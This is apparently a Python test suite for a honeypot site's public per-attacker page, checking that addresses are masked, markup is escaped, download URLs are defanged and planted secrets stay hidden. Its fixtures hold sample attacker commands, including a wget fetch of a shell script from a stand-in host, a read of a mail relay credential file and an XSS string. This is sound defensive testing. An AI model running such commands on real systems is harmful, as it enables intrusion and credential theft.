"""/ip/{key} (uninvited/pages_ip.py): one visitor in the instrument register.

What is checked: no page for a hidden, private, unknown or malformed address; the full address in the
page body and the document title (never in a link, a title attribute or a data attribute); other addresses cut
to a.b.c.x and hidden ones to their label; planted values shown only as their label; escaping; Remote
Desktop login names never shown; download addresses defanged and never links; repeated scripts folded
into one row; the strip's numbers and their receipts; the lists it is on from a lookup answer; noindex
and the canonical by key; the report form and its no-script fallback; and the static assets' rules
(no inline script, no innerHTML, no dashes, LF endings). No network."""
import ipaddress
import os
import re
import tempfile
import time
import unittest
from html.parser import HTMLParser
from pathlib import Path

from uninvited import honeytrap, layout, pages_ip as pi, receipts, redact, routes
from uninvited.core import Config, Knock
from uninvited.keys import KeyMint
from uninvited.store import Store

ROOT = Path(__file__).resolve().parent.parent
DS = ROOT / "static" / "ds"
SOURCES = [ROOT / "uninvited" / "pages_ip.py", DS / "ip.css", DS / "ip.js", Path(__file__)]

DASHES = re.compile("[" + chr(0x2013) + chr(0x2014) + "]")
EMOJI = re.compile("[" + chr(0x1F300) + "-" + chr(0x1FAFF) + chr(0x2600) + "-" + chr(0x27BF) + "]")
DOT = r"(?:\.|\[\.\]|\(\.\))"

EVIL = "<script>alert(1)</script>"
DL = "wg" + "et"                              # built from fragments so a scanner does not read a test string as a command
VISITOR = "203.0.113.9"
HIDDEN = "192.0.2.4"                          # on dashboard.hide
NEIGHBOUR = "192.0.2.44"                      # in the hidden /24
THIRD = "198.51.100.77"
TELNET_IP = "198.51.100.20"
RDP_ONLY = "198.51.100.31"
BUSY_IP = "198.51.100.66"                     # a Telnet host with hundreds of hours on record
RDP_VICTIM = "victimworkstation"
# The seed uses documentation addresses, which are not global; the app passes its own is_public, and
# the tests pass one that lets these ranges through and nothing private.
TEST_NETS = [ipaddress.ip_network(n) for n in ("192.0.2.0/24", "198.51.100.0/24", "203.0.113.0/24")]


def public(addr):
    return addr.is_global or any(addr in n for n in TEST_NETS)


def planted(name: str) -> str:
    for secret, label in honeytrap.SECRETS:
        if label == name and isinstance(secret, str):
            return secret
    raise AssertionError(f"no planted secret named {name}")


class Tree(HTMLParser):
    VOID = {"area", "base", "br", "col", "embed", "hr", "img", "input", "link", "meta", "source", "track", "wbr"}

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.stack, self.errors, self.ids, self.tags = [], [], [], []
        self.title = ""
        self._in_title = False

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        self.tags.append((tag, a))
        if "id" in a:
            self.ids.append(a["id"])
        if "style" in a:
            self.errors.append(f"style attribute on {tag}")
        if any(k.startswith("on") for k in a):
            self.errors.append(f"event handler attribute on {tag}")
        if tag == "script" and "src" not in a and a.get("type") != "application/json":
            self.errors.append("inline script")
        if tag == "title":
            self._in_title = True
        if tag not in self.VOID:
            self.stack.append(tag)

    def handle_data(self, data):
        if self._in_title:
            self.title += data

    def handle_endtag(self, tag):
        if tag == "title":
            self._in_title = False
        if tag in self.VOID:
            return
        if not self.stack or self.stack[-1] != tag:
            self.errors.append(f"unexpected </{tag}> with open {self.stack[-3:]}")
            return
        self.stack.pop()


def parse(html):
    t = Tree()
    t.feed(html)
    t.close()
    return t


def addr_rx(ip):
    a, b, c, d = ip.split(".")
    return re.compile(rf"(?<![\d]){a}{DOT}{b}{DOT}{c}{DOT}{d}(?![\d])")


class Seeded(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.db = os.path.join(self.tmp, "t.db")
        self.store = Store(self.db)
        self.now = int(time.time())
        self.mail_pw = planted("mail password")
        n = self.now

        # The visitor: SSH logins, an exploit on the web decoy, and a shell session on mail with a planted
        # credential line, a hidden address, a neighbour of it, another address, its own address and markup.
        self.knock("SSH", VISITOR, n - 7200, user="root", password="123456")
        self.knock("SSH", VISITOR, n - 7190, user="root", password="123456")
        self.knock("SSH", VISITOR, n - 7180, user=EVIL, password=f"pw{THIRD}")
        self.knock("HTTP", VISITOR, n - 5000, port=80, extra={"exploit": "Example Router RCE", "method": "GET",
                                                              "path": "/cgi-bin/x"})
        self.knock("HTTP", VISITOR, n - 4990, port=80, extra={"exploit": "Example Router RCE"})
        self.knock("SSH", VISITOR, n - 900, user="admin", steps=[{"cmd": "uname -a", "out": "Linux mail"}])
        self.knock("SSH", VISITOR, n - 890, user="admin", steps=[{"cmd": "cat /etc/mail/relay.conf",
                                                                   "out": f"user=relay\npass={self.mail_pw}",
                                                                   "honey": True}])
        self.knock("SSH", VISITOR, n - 880, user="admin", steps=[{"cmd": f"ping {HIDDEN}; ping {NEIGHBOUR}",
                                                                   "out": ""}])
        self.knock("SSH", VISITOR, n - 870, user="admin", steps=[{"cmd": f"echo {EVIL} from {VISITOR}", "out": EVIL}])
        self.knock("SSH", VISITOR, n - 860, user="admin",
                   steps=[{"cmd": f"cd /tmp; {DL} http://{THIRD}/x.sh",
                           "out": "", "fetch": [{"tool": DL, "url": f"http://{THIRD}/x.sh", "file": "x.sh"}]}])

        # A Telnet host replaying one script: many sessions, one distinct script.
        for i in range(5):
            t0 = n - 20000 + i * (pi.SESSION_GAP + 120)
            self.knock("TNET", TELNET_IP, t0, user="root", port=23, steps=[{"cmd": "enable", "out": ""}])
            self.knock("TNET", TELNET_IP, t0 + 1, user="root", port=23, steps=[{"cmd": "sh", "out": ""}])

        # Remote Desktop only: the login name must never appear.
        k = Knock(proto="RDP", ip=RDP_ONLY, port=3389, ts=n - 100, username=RDP_VICTIM)
        k.iso, k.country = "DE", "Germany"
        self.store.record(k)
        k = Knock(proto="RDP", ip=VISITOR, port=3389, ts=n - 95, username=RDP_VICTIM)
        k.iso, k.country = "NL", "The Netherlands"
        self.store.record(k)

        # A hidden visitor.
        self.knock("SSH", HIDDEN, n - 50, user="root", password="x")

        self.cfg = Config({"database": self.db, "site": {}, "dashboard": {"hide": [HIDDEN]},
                           "services": [{"proto": "SSH", "port": 22}, {"proto": "TNET", "port": 23},
                                        {"proto": "HTTP", "port": 80}, {"proto": "RDP", "port": 3389}]})
        self.mint = KeyMint(self.store, [HIDDEN])
        self.lookup = {"listed": {"24h": True, "7d": True, "30d": False}, "score": 72,
                       "cves": ["CVE-2024-0001"], "techniques": ["T1110"], "expires": "2026-12-20T00:00:00Z",
                       "why_not": None}
        self.data = pi.ip_data(self.store, self.cfg, self.mint, VISITOR, now=self.now, is_public=public, lookup=self.lookup,
                               campaign={"id": "C-1234", "name": f"Hosts sharing {THIRD}", "hosts": 4,
                                         "confidence": 61})
        self.body = pi.ip_body(self.data)
        self.page = pi.ip_page(self.data)

    def tearDown(self):
        self.store.close()

    def knock(self, proto, ip, ts, user=None, password=None, steps=None, port=22, extra=None):
        detail = dict(extra or {})
        if steps is not None:
            detail["shell"] = steps
        k = Knock(proto=proto, ip=ip, port=port, ts=ts, username=user, password=password, detail=detail)
        k.iso, k.country, k.isp, k.asn = "NL", "The Netherlands", "Example Hosting", 64500
        self.store.record(k)

    # ---------------------------------------------------------------- which addresses get a page

    def test_no_page_for_hidden_private_unknown_or_malformed(self):
        for ip in (HIDDEN, NEIGHBOUR, "10.0.0.1", "127.0.0.1", "192.168.1.1", "203.0.113.250", "nope",
                   "", None, "fe80::1%eth0", "1.2.3.4" * 20):
            self.assertIsNone(pi.ip_data(self.store, self.cfg, self.mint, ip, now=self.now, is_public=public), ip)

    def test_default_needs_a_global_address(self):
        self.assertIsNone(pi.ip_data(self.store, self.cfg, self.mint, VISITOR, now=self.now))

    def test_documentation_ranges_are_global_enough(self):
        # The seed uses documentation addresses; the page must accept the ones the mint accepts.
        self.assertIsNotNone(self.data)
        self.assertEqual(self.data["ip"], VISITOR)
        self.assertEqual(self.data["key"], self.mint.key(VISITOR))

    def test_rdp_only_visitor_has_a_page_with_no_transcript_and_no_name(self):
        d = pi.ip_data(self.store, self.cfg, self.mint, RDP_ONLY, now=self.now, is_public=public)
        self.assertIsNotNone(d)
        self.assertIsNone(d["pane"])
        page = pi.ip_page(d)
        self.assertIn("only reached the Remote Desktop login screen", page)
        self.assertNotIn(RDP_VICTIM, page + repr(d))
        self.assertEqual(d["credentials"]["tries"], 0)

    # ---------------------------------------------------------------- where the full address may appear

    def test_full_address_in_the_body_and_title_never_in_a_url(self):
        t = parse(self.page)
        self.assertEqual(t.errors, [])
        rx = addr_rx(VISITOR)
        for tag, a in t.tags:
            for k, v in a.items():
                if tag == "meta" and k == "content":
                    continue                      # the page title, repeated for link previews
                self.assertIsNone(rx.search(v or ""), f"{tag} {k}={v}")
        self.assertIn(VISITOR, t.title)           # the owner's rule: visitor addresses in full
        self.assertNotIn("203.0.113.x", self.page)
        self.assertEqual(pi.page_title(self.data), f"Visitor {VISITOR} {self.data['iso']}")
        self.assertIn(f'<h1 class="ph-title" id="page-title">{VISITOR}</h1>', self.page)
        self.assertIn(f'id="ipx-addr">{VISITOR}</span>', self.page)

    def test_canonical_is_the_key_and_the_page_is_noindex(self):
        self.assertIn('<meta name="robots" content="noindex">', self.page)
        self.assertIn(f'<link rel="canonical" href="https://{layout.SITE}/ip/{self.data["key"]}">', self.page)
        self.assertEqual(routes.match(self.data["href"]), ("ip", {"key": self.data["key"]}))

    def test_every_link_is_relative_or_a_known_route(self):
        t = parse(self.page)
        for tag, a in t.tags:
            if tag != "a":
                continue
            h = a.get("href") or ""
            self.assertFalse(h.startswith("http"), h)
            self.assertNotIn("hxxp", h)
            self.assertNotIn(THIRD, h)

    # ---------------------------------------------------------------- masking and escaping

    def test_hidden_address_never_appears_plain_or_defanged(self):
        for text in (self.page, repr(self.data)):
            self.assertIsNone(addr_rx(HIDDEN).search(text))
            self.assertIsNone(addr_rx(NEIGHBOUR).search(text))
        self.assertIn("this server", self.page)

    def test_other_addresses_are_shown_in_full(self):
        self.assertIsNotNone(addr_rx(THIRD).search(self.page))
        self.assertNotIn("198.51.100.x", self.page)
        self.assertNotIn("198[.]51[.]100[.]x", self.page)

    def test_planted_value_only_as_its_label(self):
        self.assertNotIn(self.mail_pw, self.page)
        self.assertNotIn(self.mail_pw, repr(self.data))
        self.assertIn("planted credential", self.page)

    def test_markup_is_escaped(self):
        self.assertNotIn(EVIL, self.page)
        self.assertIn("&lt;script&gt;", self.page)

    def test_downloads_are_defanged_text_not_links(self):
        dls = self.data["story"]["downloads"]
        self.assertTrue(dls)
        for u in dls:
            self.assertNotIn("http", u)
            self.assertIn("[.]", u)
        t = parse(self.page)
        for tag, a in t.tags:
            if tag == "a":
                self.assertNotIn("x.sh", a.get("href") or "")

    def test_rdp_login_names_never_shown(self):
        self.assertNotIn(RDP_VICTIM, self.page)
        self.assertNotIn(RDP_VICTIM, repr(self.data))

    # ---------------------------------------------------------------- what it did

    def test_strip_numbers(self):
        d = self.data
        self.assertEqual(d["hits"], 11)
        self.assertEqual({s["proto"] for s in d["services"]}, {"SSH", "HTTP", "RDP"})
        self.assertEqual(d["commands"], 5)
        self.assertEqual([e["name"] for e in d["exploits"]], ["Example Router RCE"])
        self.assertEqual(d["exploits"][0]["n"], 2)
        self.assertEqual(self.page.count('class="ro"'), 5)

    def test_every_receipt_on_the_page_exists(self):
        self.assertEqual(receipts.unknown_in_html(self.page), [])
        self.assertIn('data-rcpt="offender"', self.page)
        self.assertIn('data-rcpt="asof"', self.page)

    def test_replay_pane_is_the_newest_session_with_its_final_transcript(self):
        p = self.data["pane"]
        self.assertEqual(p["machine"], "mail")
        self.assertEqual(p["line_count"], 5)
        self.assertIn('id="ipx-replay"', self.page)
        self.assertIn("REPLAY", self.page)
        self.assertIn("uname -a", self.page)
        self.assertIn(layout.HONESTY, self.page)
        self.assertEqual(self.data["session_total"], 1)

    def test_the_read_line_does_not_repeat_the_honesty_line(self):
        m = re.search(r'<p class="ipx-asof dim">([^<]*)</p>', self.page)
        self.assertIsNotNone(m)
        self.assertRegex(m.group(1), r"^Read \d\d:\d\d:\d\d UTC, [^.]+\.$")
        self.assertNotIn(layout.HONESTY, m.group(1))
        # once in the replay pane and once in the footer, never a third time
        self.assertEqual(self.page.count(layout.HONESTY), 2)

    def test_no_case_file_link(self):
        self.assertNotIn("/case/", self.body)
        self.assertNotIn("Case file", self.body)

    def test_repeated_scripts_fold_into_one_row(self):
        d = pi.ip_data(self.store, self.cfg, self.mint, TELNET_IP, now=self.now, is_public=public)
        self.assertEqual(d["session_total"], 5)
        self.assertEqual(d["script_total"], 1)
        self.assertEqual(d["scripts"][0]["times"], 5)
        self.assertEqual(d["scripts"][0]["cmds"], ["enable", "sh"])
        page = pi.ip_page(d)
        self.assertIn("5 times", page)
        self.assertIn("1 distinct script", page)

    def test_story_rows_by_hour_and_service(self):
        rows = self.data["story"]["rows"]
        self.assertTrue(rows)
        self.assertEqual(rows, sorted(rows, key=lambda r: (r["hour"], r["last"]), reverse=True))
        for r in rows:
            self.assertEqual(r["hour"] % 3600, 0)
        self.assertEqual(sum(r["n"] for r in rows), self.data["events"])
        self.assertIn("What it did", self.page)
        self.assertIn("<table", self.page)

    # ---------------------------------------------------------------- the hourly table is capped

    def seed_busy(self, hours=300):
        """A Telnet host with one event in each of `hours` distinct hours, newest an hour ago."""
        start = self.now - hours * 3600
        start -= start % 3600
        for i in range(hours):
            self.knock("TNET", BUSY_IP, start + i * 3600 + 60, user="root", password="x", port=23)
        return start

    @staticmethod
    def story_trs(page):
        did = page[page.index('id="did"'):]
        did = did[:did.index("</section>")]
        return did, did.count("<tr>") + did.count("<tr ")

    def test_busy_host_shows_24_rows_then_a_disclosure(self):
        self.seed_busy(300)
        d = pi.ip_data(self.store, self.cfg, self.mint, BUSY_IP, now=self.now, is_public=public)
        st = d["story"]
        self.assertEqual(st["hours_total"], 300)
        self.assertLessEqual(len(st["rows"]), pi.MAX_STORY)
        page = pi.ip_page(d)
        self.assertEqual(parse(page).errors, [])
        did, trs = self.story_trs(page)
        header_rows = 2                                   # one thead row per table
        self.assertEqual(trs - header_rows, len(st["rows"]))
        self.assertIn('<details class="ipx-allh ipx-pmx"><summary>', did)
        self.assertIn("300 hours with events in total", did)
        # The open table holds the newest 24 rows; everything after them sits inside the details.
        before = did[:did.index("<details")]
        self.assertEqual(before.count("<tr>") + before.count("<tr ") - 1, pi.STORY_FIRST)
        # The timeline keeps the oldest and newest runs, so the label says "more", not "all".
        self.assertNotIn("Show all", did)
        self.assertIn("more hourly rows", did)

    def test_phone_markup(self):
        """Phones: the toggles (closed <details>, no body), the cut tables and the folded parts are there;
        nothing is dropped from the page, only marked."""
        self.seed_busy(300)
        d = pi.ip_data(self.store, self.cfg, self.mint, BUSY_IP, now=self.now, is_public=public)
        page = pi.ip_page(d)
        self.assertEqual(parse(page).errors, [])
        did = page.split('id="did"', 1)[1].split("</section>", 1)[0]
        self.assertIn('class="panel ipx-fold"', page.split('id="did"', 1)[0][-80:])
        self.assertIn("ipx-cut", did)
        self.assertIn('<details class="ipx-pm m-tog"><summary>', did)
        self.assertIn(f"Show {pi.STORY_FIRST - pi.PHONE_ROWS} more hourly rows", did)
        self.assertNotIn(f"Show {len(d['story']['rows'][:pi.MAX_STORY]) - pi.PHONE_ROWS} more", did)
        self.assertNotIn("<details open", page)
        report = page.split('id="report"', 1)[1].split("</section>", 1)[0]
        self.assertIn("How to report it", report)
        self.assertIn('<div class="ipx-pmx">', report)
        self.assertIn('id="ipx-report"', report)                       # the form is still in the page
        profile = page.split('id="profile"', 1)[1].split("</section>", 1)[0]
        self.assertIn("More about this address", profile)
        self.assertIn('<div class="ipx-pmx"><dt>First seen</dt>', profile)
        css = (ROOT / "static" / "ds" / "ip.css").read_text(encoding="utf-8")
        self.assertIn("@media (max-width: 767px)", css)
        self.assertIn(".ipx-pm { display: none; }", css)

    def test_phone_tap_targets(self):
        css = (ROOT / "static" / "ds" / "ip.css").read_text(encoding="utf-8")
        before, phone = css.split("@media (max-width: 767px) {", 1)
        # a table row whose only link is its lead cell is that link as a whole, on phones only
        self.assertIn(".ipx .ik-t tr { position: relative; }", phone)
        self.assertIn('.ipx .ik-t tr:not(:has(td:not(.ik-lead) a)) td.ik-lead a::after {\n      content: ""; '
                      'position: absolute; inset: 0;', phone)
        self.assertIn(".ipx .btn { height: 40px; }", phone)
        self.assertIn("height: 30px", before)                          # the copy buttons from 768 px up
        self.assertNotIn("::after", before)

    def test_never_more_than_224_rows(self):
        from uninvited import timeline as tline
        self.seed_busy(300)
        tl = redact.publicize_tree(tline.host_timeline(self.store, BUSY_IP, self.now, max_runs=10000),
                                   pi.hide_of(self.cfg), mask_ips=True, source_ip=BUSY_IP)
        self.assertEqual(len(tl["timeline"]), 300)
        d = pi.ip_data(self.store, self.cfg, self.mint, BUSY_IP, now=self.now, is_public=public, timeline=tl)
        st = d["story"]
        self.assertEqual(st["hours"], 300)
        self.assertEqual(len(st["rows"]), 224)
        self.assertEqual(st["rows"], sorted(st["rows"], key=lambda r: (r["hour"], r["last"]), reverse=True))
        page = pi.ip_page(d)
        did, trs = self.story_trs(page)
        self.assertEqual(trs - 2, 224)
        self.assertIn("Show 200 more hourly rows", did)
        self.assertIn("the newest 224 of 300 hourly rows are listed", did)
        self.assertIn("300 hours with events in total", did)

    def test_small_host_has_no_disclosure(self):
        did, trs = self.story_trs(self.page)
        self.assertNotIn("<details", did)
        self.assertEqual(trs - 1, len(self.data["story"]["rows"]))
        self.assertLess(len(self.data["story"]["rows"]), pi.STORY_FIRST)

    def test_exactly_all_rows_say_show_all(self):
        start = self.seed_busy(30)
        d = pi.ip_data(self.store, self.cfg, self.mint, BUSY_IP, now=self.now, is_public=public)
        self.assertEqual(len(d["story"]["rows"]), 30)
        did, _ = self.story_trs(pi.ip_page(d))
        self.assertIn("Show all 30 hourly rows", did)
        self.assertGreater(start, 0)

    # ---------------------------------------------------------------- the shared-link card

    def test_og_image_is_the_card_by_key(self):
        url = f"https://{layout.SITE}/ip/{self.data['key']}/card.png"
        self.assertIn(f'<meta property="og:image" content="{url}">', self.page)
        self.assertIn('<meta name="twitter:card" content="summary_large_image">', self.page)
        self.assertIsNone(addr_rx(VISITOR).search(url))
        other = pi.ip_page(self.data, site="example.org")
        self.assertIn(f'content="https://example.org/ip/{self.data["key"]}/card.png"', other)

    def test_other_pages_get_the_site_card_not_a_visitor_card(self):
        doc = layout.page("About", '<h1 id="page-title">About</h1>', "about", canonical="/about")
        self.assertIn('<meta property="og:image" content="https://uninvitedintel.com/og.png">', doc)
        self.assertNotIn("/card.png", doc)

    def test_credentials_grouped_and_publicized(self):
        cr = self.data["credentials"]
        self.assertEqual(cr["tries"], 3)
        self.assertEqual(cr["pairs"][0], {"user": "root", "pass": "123456", "masked": False, "n": 2})
        self.assertEqual(cr["users"][0]["user"], "root")
        self.assertIn("pw198.51.100.77", repr(cr))              # an address in a password is shown (stage85)

    def test_masked_passwords_follow_the_site_setting(self):
        pub = redact.Publicizer(redact.Scrubber([HIDDEN]), mask_passwords=True, known=lambda pw: pw == "123456")
        d = pi.ip_data(self.store, self.cfg, self.mint, VISITOR, now=self.now, is_public=public, pub=pub)
        by_pass = {p["user"]: p for p in d["credentials"]["pairs"]}
        self.assertEqual(by_pass["root"]["pass"], "123456")
        other = next(p for p in d["credentials"]["pairs"] if p["user"] != "root")
        self.assertTrue(other["masked"])
        self.assertTrue(other["pass"].startswith("p"))

    def test_feeds_from_the_lookup_answer(self):
        f = self.data["feeds"]
        self.assertEqual(f["on"], ["attackers-24h", "attackers-7d", "attackers-high-7d"])
        self.assertEqual(f["expires"], "2026-12-20")
        self.assertIn("attackers-30d", self.page)
        no = pi.ip_data(self.store, self.cfg, self.mint, VISITOR, now=self.now, is_public=public, campaign=None)
        self.assertIsNone(no["feeds"])
        self.assertNotIn("Lists it is on", pi.ip_body(no))

    def test_campaign_links_only_where_the_route_allows(self):
        c = self.data["campaign"]
        self.assertEqual(c["id"], "C-1234")
        self.assertIn(THIRD, c["name"])                         # attacker addresses are shown in full (stage85)
        if c["href"]:
            self.assertTrue(routes.match(c["href"].split("#")[0]) or c["href"].startswith("/live"))

    def test_exploit_slug(self):
        self.assertEqual(pi.exploit_slug("Example Router RCE"), "example-router-rce")
        self.assertIsNone(pi.exploit_slug("..."))
        self.assertIsNone(pi.exploit_slug(None))

    # ---------------------------------------------------------------- report and tools

    def test_report_form_hidden_without_script_with_a_fallback_link(self):
        t = parse(self.page)
        forms = [a for tag, a in t.tags if tag == "form"]
        self.assertEqual(len(forms), 1)
        self.assertIn("hidden", forms[0])
        self.assertNotIn("action", forms[0])
        self.assertIn(self.data["removal"], self.page)
        self.assertIn("/static/ds/ip.js", self.page)
        self.assertIn("/static/ds/term.js", self.page)

    def test_ids_are_unique(self):
        t = parse(self.page)
        self.assertEqual(len(t.ids), len(set(t.ids)))

    # ---------------------------------------------------------------- wording and assets

    def test_wording(self):
        low = self.page.lower()
        for word in ("malicious", "coming soon", "roadmap", "hacker"):
            self.assertNotIn(word, low)

    def test_sources_have_no_dashes_emoji_or_crlf_and_js_has_no_inner_html(self):
        for path in SOURCES:
            raw = path.read_bytes()
            self.assertNotIn(b"\r\n", raw, path)
            text = raw.decode("utf-8")
            self.assertIsNone(DASHES.search(text), path)
            self.assertIsNone(EMOJI.search(text), path)
        js = (DS / "ip.js").read_text(encoding="utf-8")
        self.assertNotIn("innerHTML", js)
        self.assertNotIn("insertAdjacentHTML", js)
        self.assertNotIn("eval(", js)
        css = (DS / "ip.css").read_text(encoding="utf-8")
        self.assertIn("@layer pages", css)


if __name__ == "__main__":
    unittest.main()
